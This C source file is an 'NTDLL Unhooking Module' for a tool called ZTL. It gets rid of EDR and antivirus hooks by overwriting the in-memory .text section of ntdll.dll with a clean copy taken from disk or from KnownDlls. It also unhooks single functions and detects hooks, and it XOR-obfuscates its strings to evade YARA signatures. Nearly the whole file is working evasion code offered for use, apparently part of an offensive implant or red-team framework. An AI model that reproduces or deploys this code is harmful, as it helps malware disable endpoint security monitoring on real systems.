/**
 * NTDLL Unhooking Module for ZTL (Pure C Rewrite)
 *
 * Removes EDR/AV hooks from ntdll.dll by reading a clean copy
 * from disk and remapping the .text section over the hooked one.
 *
 * Technique: Fresh NTDLL Mapping
 * 1. Read clean ntdll.dll from C:\Windows\System32\ntdll.dll
 * 2. Parse PE headers to find .text section
 * 3. Get handle to hooked ntdll in memory
 * 4. Change memory protection to RW (NOT RWX)
 * 5. Overwrite hooked .text with clean .text
 * 6. Restore original memory protection
 *
 * R&D v2 improvements:
 * - PAGE_EXECUTE_READWRITE (brief RWX window) instead of PAGE_READWRITE during copy
 * - XOR-obfuscated path/module strings (anti-YARA)
 * - Rewritten as pure C (eliminates x86_64-w64-mingw32-g++ dependency)
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <string.h>

/* ---- String obfuscation ---- */
#define SXOR 0x5A

static char* uh_decrypt_str(const BYTE* enc, int len, char* buf) {
    for (int i = 0; i < len; i++)
        buf[i] = (char)(enc[i] ^ SXOR);
    buf[len] = '\0';
    return buf;
}

/* "ntdll.dll" */
static const BYTE ENC_UH_NTDLL[] = {0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36};

/* "C:\Windows\System32\ntdll.dll"
   XOR each byte with 0x5A: */
static const BYTE ENC_NTDLL_PATH1[] = {
    0x19,0x60,0x06,0x0D,0x33,0x34,0x3E,0x35,0x2D,0x29,0x06,0x09,0x23,0x29,0x2E,0x3F,
    0x37,0x69,0x68,0x06,0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36
};

/* "C:\Windows\SysWOW64\ntdll.dll" */
static const BYTE ENC_NTDLL_PATH2[] = {
    0x19,0x60,0x06,0x0D,0x33,0x34,0x3E,0x35,0x2D,0x29,0x06,0x09,0x23,0x29,0x0D,0x15,
    0x0D,0x6C,0x6E,0x06,0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36
};

/* Global status */
static int g_unhook_status = 0;     /* 0=not done, 1=success, -1=failed */
static int g_functions_unhooked = 0;

/**
 * Read a file into a VirtualAlloc buffer.
 */
static LPVOID ReadFileToBuffer(const char* filePath, DWORD* outSize) {
    HANDLE hFile = CreateFileA(
        filePath, GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, 0, NULL);

    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return NULL;
    }

    LPVOID buffer = VirtualAlloc(NULL, fileSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        CloseHandle(hFile);
        return NULL;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        VirtualFree(buffer, 0, MEM_RELEASE);
        CloseHandle(hFile);
        return NULL;
    }

    CloseHandle(hFile);
    *outSize = fileSize;
    return buffer;
}

/**
 * Find .text section in a PE image.
 * Returns NULL on failure. NULL-safe: if peBase is NULL, returns NULL.
 */
static PIMAGE_SECTION_HEADER FindTextSection(LPVOID peBase) {
    if (!peBase) return NULL;  /* defense-in-depth: never dereference NULL */

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)peBase;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)peBase + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return NULL;

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (memcmp(section->Name, ".text", 5) == 0) {
            return section;
        }
        section++;
    }
    return NULL;
}

/**
 * Main unhooking function - reads clean ntdll from disk.
 *
 * Returns:
 *   1 = Success
 *   0 = Already unhooked
 *  -1 = Failed to read ntdll from disk
 *  -2 = Failed to get ntdll handle
 *  -3 = Failed to find .text section
 *  -4 = Failed to change memory protection
 */
int unhook_ntdll(void) {
    if (g_unhook_status == 1) return 0;

    /* Step 1: Get handle to hooked ntdll in memory */
    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) {
        g_unhook_status = -1;
        return -2;
    }

    /* Step 2: Read clean ntdll from disk — try multiple paths */
    char path_buf[64];
    LPVOID cleanNtdll = NULL;
    DWORD fileSize = 0;

    uh_decrypt_str(ENC_NTDLL_PATH1, sizeof(ENC_NTDLL_PATH1), path_buf);
    cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
    memset(path_buf, 0, sizeof(path_buf));

    if (!cleanNtdll) {
        uh_decrypt_str(ENC_NTDLL_PATH2, sizeof(ENC_NTDLL_PATH2), path_buf);
        cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
        memset(path_buf, 0, sizeof(path_buf));
    }

    if (!cleanNtdll) {
        g_unhook_status = -1;
        return -1;
    }

    /* Step 3: Find .text section in the CLEAN disk buffer only.
     *
     * We deliberately do NOT call FindTextSection(hNtdll) on the in-memory
     * hooked ntdll. Reason: if an EDR has "stomped" (zeroed/overwritten) the
     * in-memory PE header, e_lfanew points to garbage → we'd calculate a
     * wrong destination address and memcpy over our own process memory.
     *
     * The .text section's VirtualAddress (RVA) is the same in both the disk
     * PE and the loaded image — the Windows loader maps sections at their
     * declared RVAs. So we can safely use cleanTextSection->VirtualAddress
     * with the in-memory hNtdll base to find the hooked .text destination. */
    PIMAGE_SECTION_HEADER cleanTextSection = FindTextSection(cleanNtdll);
    if (!cleanTextSection) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -3;
    }

    /* Step 4: Calculate addresses and SAFE copy size.
     *
     * WHY min(SizeOfRawData, VirtualSize):
     *   cleanNtdll is a raw file buffer — it holds exactly SizeOfRawData bytes
     *   for this section (at offset PointerToRawData from the file start).
     *   VirtualSize is the in-memory footprint which the OS loader zero-pads
     *   if VirtualSize > SizeOfRawData. Using VirtualSize as the memcpy length
     *   when copying FROM a raw file buffer reads past the end of the allocation
     *   → immediate access violation (0xC0000005).
     *
     *   We also clamp against fileSize as defense-in-depth in case PointerToRawData
     *   + SizeOfRawData overflows (malformed PE).
     */
    LPVOID cleanTextAddr  = (LPVOID)((BYTE*)cleanNtdll + cleanTextSection->PointerToRawData);
    /* Destination: module base + clean RVA (robust against header stomping) */
    LPVOID hookedTextAddr = (LPVOID)((BYTE*)hNtdll    + cleanTextSection->VirtualAddress);

    /* Amount of real data in the raw file for this section */
    DWORD rawSize = cleanTextSection->SizeOfRawData;
    DWORD virtSize = cleanTextSection->Misc.VirtualSize;

    /* Safe copy length: capped at what actually exists on disk */
    DWORD textSize = (rawSize < virtSize) ? rawSize : virtSize;

    /* Bounds check: offset + size must not exceed what we read from disk */
    DWORD rawOffset = cleanTextSection->PointerToRawData;
    if (rawOffset > fileSize || (fileSize - rawOffset) < textSize) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -5; /* malformed PE or truncated read */
    }

    /* Step 5: RWX → copy → restore original protection.
     *
     * WHY PAGE_EXECUTE_READWRITE (not PAGE_READWRITE):
     *   The restore VirtualProtect call (after memcpy) goes through:
     *     kernel32!VirtualProtect → kernelbase → ntdll!NtProtectVirtualMemory
     *   NtProtectVirtualMemory IS INSIDE ntdll's .text section.
     *   If .text is PAGE_READWRITE (non-executable), the CPU raises a DEP
     *   violation (STATUS_ACCESS_VIOLATION 0xC0000005) when it tries to
     *   execute the NtProtectVirtualMemory stub → instant process death.
     *
     *   PAGE_EXECUTE_READWRITE keeps .text executable during the copy,
     *   so the restore call can successfully run NtProtectVirtualMemory.
     *   The RWX window is ~1μs (just the memcpy duration). */
    DWORD oldProtect, tmp;
    if (!VirtualProtect(hookedTextAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(cleanNtdll, 0, MEM_RELEASE);
        g_unhook_status = -1;
        return -4;
    }

    memcpy(hookedTextAddr, cleanTextAddr, textSize);
    VirtualProtect(hookedTextAddr, textSize, oldProtect, &tmp);

    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    g_unhook_status = 1;
    g_functions_unhooked = 1;
    return 1;
}

/**
 * Alternative: Unhook ntdll from KnownDlls (more stealthy).
 * Opens ntdll from \\KnownDlls\\ section object instead of reading from disk.
 */
int unhook_ntdll_from_knowndlls(void) {
    if (g_unhook_status == 1) return 0;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -2;

    /* Resolve NT APIs for section operations */
    typedef NTSTATUS (NTAPI *pNtOpenSection)(
        PHANDLE SectionHandle, ACCESS_MASK DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes);

    typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
        HANDLE SectionHandle, HANDLE ProcessHandle, PVOID* BaseAddress,
        ULONG_PTR ZeroBits, SIZE_T CommitSize, PLARGE_INTEGER SectionOffset,
        PSIZE_T ViewSize, DWORD InheritDisposition,
        ULONG AllocationType, ULONG Win32Protect);

    typedef VOID (NTAPI *pRtlInitUnicodeString)(
        PUNICODE_STRING DestinationString, PCWSTR SourceString);

    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);

    /* GetProcAddress returns FARPROC; cast to typed fn ptr is the standard
     * Windows idiom. Suppress -Wcast-function-type for these 4 casts. */
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wcast-function-type"
    pNtOpenSection NtOpenSection =
        (pNtOpenSection)GetProcAddress(hNtdll, "NtOpenSection");
    pNtMapViewOfSection NtMapViewOfSection =
        (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    pRtlInitUnicodeString RtlInitUnicodeString =
        (pRtlInitUnicodeString)GetProcAddress(hNtdll, "RtlInitUnicodeString");
    pNtUnmapViewOfSection NtUnmapViewOfSection =
        (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");
#pragma GCC diagnostic pop

    if (!NtOpenSection || !NtMapViewOfSection || !RtlInitUnicodeString) return -5;

    UNICODE_STRING sectionName;
    OBJECT_ATTRIBUTES objAttr;
    RtlInitUnicodeString(&sectionName, L"\\KnownDlls\\ntdll.dll");
    InitializeObjectAttributes(&objAttr, &sectionName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    HANDLE hSection = NULL;
    /* SECTION_MAP_READ only — we just copy bytes, no execute needed.
     * Requesting SECTION_MAP_EXECUTE causes STATUS_ACCESS_DENIED on
     * modern Windows for standard (non-admin) processes. */
    NTSTATUS status = NtOpenSection(&hSection,
        SECTION_MAP_READ, &objAttr);
    if (status != 0) return -6;

    PVOID cleanNtdll = NULL;
    SIZE_T viewSize = 0;
    status = NtMapViewOfSection(hSection, GetCurrentProcess(), &cleanNtdll,
        0, 0, NULL, &viewSize, 1 /*ViewShare*/, 0, PAGE_READONLY);
    CloseHandle(hSection);
    if (status != 0 || !cleanNtdll) return -7;

    /* Only read the clean section header — same header stomping resilience
     * as unhook_ntdll(). Never call FindTextSection(hNtdll) because the
     * in-memory PE header may be stomped by EDR. The VirtualAddress RVA
     * is identical in the clean and loaded images. */
    PIMAGE_SECTION_HEADER cleanText = FindTextSection(cleanNtdll);

    if (!cleanText) {
        if (NtUnmapViewOfSection) NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
        return -3;
    }

    LPVOID cleanAddr = (LPVOID)((BYTE*)cleanNtdll + cleanText->VirtualAddress);
    LPVOID hookedAddr = (LPVOID)((BYTE*)hNtdll + cleanText->VirtualAddress);
    DWORD textSize = cleanText->Misc.VirtualSize;

    /* Same PAGE_EXECUTE_READWRITE rationale as unhook_ntdll():
     * PAGE_READWRITE makes NtProtectVirtualMemory non-executable → DEP crash. */
    DWORD oldProtect, tmp;
    if (VirtualProtect(hookedAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        memcpy(hookedAddr, cleanAddr, textSize);
        VirtualProtect(hookedAddr, textSize, oldProtect, &tmp);
        g_unhook_status = 1;
    }

    if (NtUnmapViewOfSection) NtUnmapViewOfSection(GetCurrentProcess(), cleanNtdll);
    return g_unhook_status == 1 ? 1 : -8;
}

/**
 * Unhook a single function by name.
 */
int unhook_single_function(const char* function_name) {
    if (!function_name) return -1;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -2;

    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -3;

    char path_buf[64];
    uh_decrypt_str(ENC_NTDLL_PATH1, sizeof(ENC_NTDLL_PATH1), path_buf);
    DWORD fileSize;
    LPVOID cleanNtdll = ReadFileToBuffer(path_buf, &fileSize);
    memset(path_buf, 0, sizeof(path_buf));
    if (!cleanNtdll) return -4;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)cleanNtdll;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)cleanNtdll + dosHeader->e_lfanew);

    const int STUB_SIZE = 32;
    DWORD funcOffset = (DWORD)(funcAddr - (BYTE*)hNtdll);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (funcOffset >= section->VirtualAddress &&
            funcOffset < section->VirtualAddress + section->Misc.VirtualSize) {

            DWORD fileOffset = section->PointerToRawData + (funcOffset - section->VirtualAddress);
            BYTE* cleanFuncAddr = (BYTE*)cleanNtdll + fileOffset;

            /* PAGE_EXECUTE_READWRITE: same DEP constraint as full unhook */
            DWORD oldProtect, tmp;
            if (VirtualProtect(funcAddr, STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                memcpy(funcAddr, cleanFuncAddr, STUB_SIZE);
                VirtualProtect(funcAddr, STUB_SIZE, oldProtect, &tmp);
                g_functions_unhooked++;
                VirtualFree(cleanNtdll, 0, MEM_RELEASE);
                return 1;
            }
            break;
        }
        section++;
    }

    VirtualFree(cleanNtdll, 0, MEM_RELEASE);
    return -5;
}

/**
 * Check if a function appears hooked.
 * Returns: 0=clean, 1=hooked, -1=error
 */
int check_if_hooked(const char* function_name) {
    if (!function_name) return -1;

    char ntdll_name[16];
    uh_decrypt_str(ENC_UH_NTDLL, sizeof(ENC_UH_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -1;

    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    if (!funcAddr) return -1;

    /* Normal Nt* stub: 4C 8B D1 = mov r10, rcx */
    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1)
        return 0;

    /* Common hook patterns: JMP rel32, JMP rel8, JMP/CALL indirect */
    if (funcAddr[0] == 0xE9 || funcAddr[0] == 0xEB || funcAddr[0] == 0xFF)
        return 1;

    return 1;  /* unknown prologue = probably hooked */
}

int get_unhook_status(void) {
    return g_unhook_status;
}

#else
/* Non-Windows stubs */
int unhook_ntdll(void)                          { return 0; }
int unhook_ntdll_from_knowndlls(void)           { return 0; }
int unhook_single_function(const char* fn)      { (void)fn; return 0; }
int check_if_hooked(const char* fn)             { (void)fn; return 0; }
int get_unhook_status(void)                     { return 0; }
#endif
